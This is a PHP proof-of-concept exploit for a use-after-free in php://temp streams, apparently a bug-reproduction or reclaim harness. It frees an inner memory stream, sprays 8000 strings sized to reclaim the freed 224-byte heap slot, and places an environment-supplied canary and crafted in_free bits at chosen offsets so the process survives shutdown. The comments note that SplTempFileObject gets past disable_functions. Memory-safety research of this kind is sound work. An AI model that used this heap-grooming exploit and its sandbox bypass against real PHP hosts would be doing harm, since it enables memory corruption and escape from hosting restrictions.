<?php
error_reporting(0);

// Bug 21221: php_stream UAF via enclosed stream in php://temp
//
// php://temp creates a temp_stream (outer) + memory_stream (inner, 208 bytes → bin 224).
// fclose on memory_stream frees it. During shutdown, SplTempFileObject destructor
// closes temp_stream → php_stream_temp_close → _php_stream_free_enclosed(memory_stream)
// → accesses freed memory at offset 144 (ctx field).
//
// SplTempFileObject bypasses disable_functions (fopen is disabled) since it
// calls php_stream_temp_create_ex directly from C.

// Phase 1: Create php://temp via SplTempFileObject
$before = get_resources();
$spl = new SplTempFileObject();
$after = get_resources();
$new = array_diff_key($after, $before);

// Last new resource is the inner memory_stream
$mem = end($new);

// Free the memory_stream (208 bytes → bin 224, freed at streams.c:530)
fclose($mem);

// Spray to reclaim the bin-224 slot
// _ZSTR_STRUCT_SIZE(199) = 24 + 199 + 1 = 224 → exact bin 224 match
$canary_hex = getenv('RECLAIM_CANARY');
$canary = ($canary_hex !== false && $canary_hex !== '') ? hex2bin($canary_hex) : '';

$base = str_repeat("\x00", 199);
if ($canary !== '' && $canary !== false) {
    // Place canary at access_offset 116 (flags field) from allocation start
    // zend_string val starts at offset 24, so content offset = 116 - 24 = 92
    // Offset 144 (ctx) stays NULL to avoid pointer dereference crash
    $off = 92;
    for ($j = 0; $j < strlen($canary) && ($off + $j) < 199; $j++) {
        $base[$off + $j] = $canary[$j];
    }
}

// Also set in_free bits to non-zero at offset 96 (content offset 72) to prevent
// _php_stream_free from proceeding past the use site and crashing.
// in_free is bits 1-2 of uint16 at byte 96. Setting byte to 0x06 = in_free=3.
$base[72] = "\x06";

$spray = [];
for ($i = 0; $i < 8000; $i++) {
    $s = $base;
    $s[0] = chr($i & 0xff);
    $s[1] = chr(($i >> 8) & 0xff);
    $spray[] = $s;
}

// Keep spray alive through shutdown via circular reference leak
gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];
$GLOBALS['_ca'][] = $spray;

fwrite(STDERR, "[*] 21221 stream UAF reclaim: sprayed 8000 × 224B strings\n");

// Shutdown order:
// 1. Object destructors: SplTempFileObject dtor → php_stream_temp_close
//    → _php_stream_free_enclosed(memory_stream) → accesses freed memory at offset 144
// 2. If in_free is non-zero in sprayed data, _php_stream_free returns early → no crash
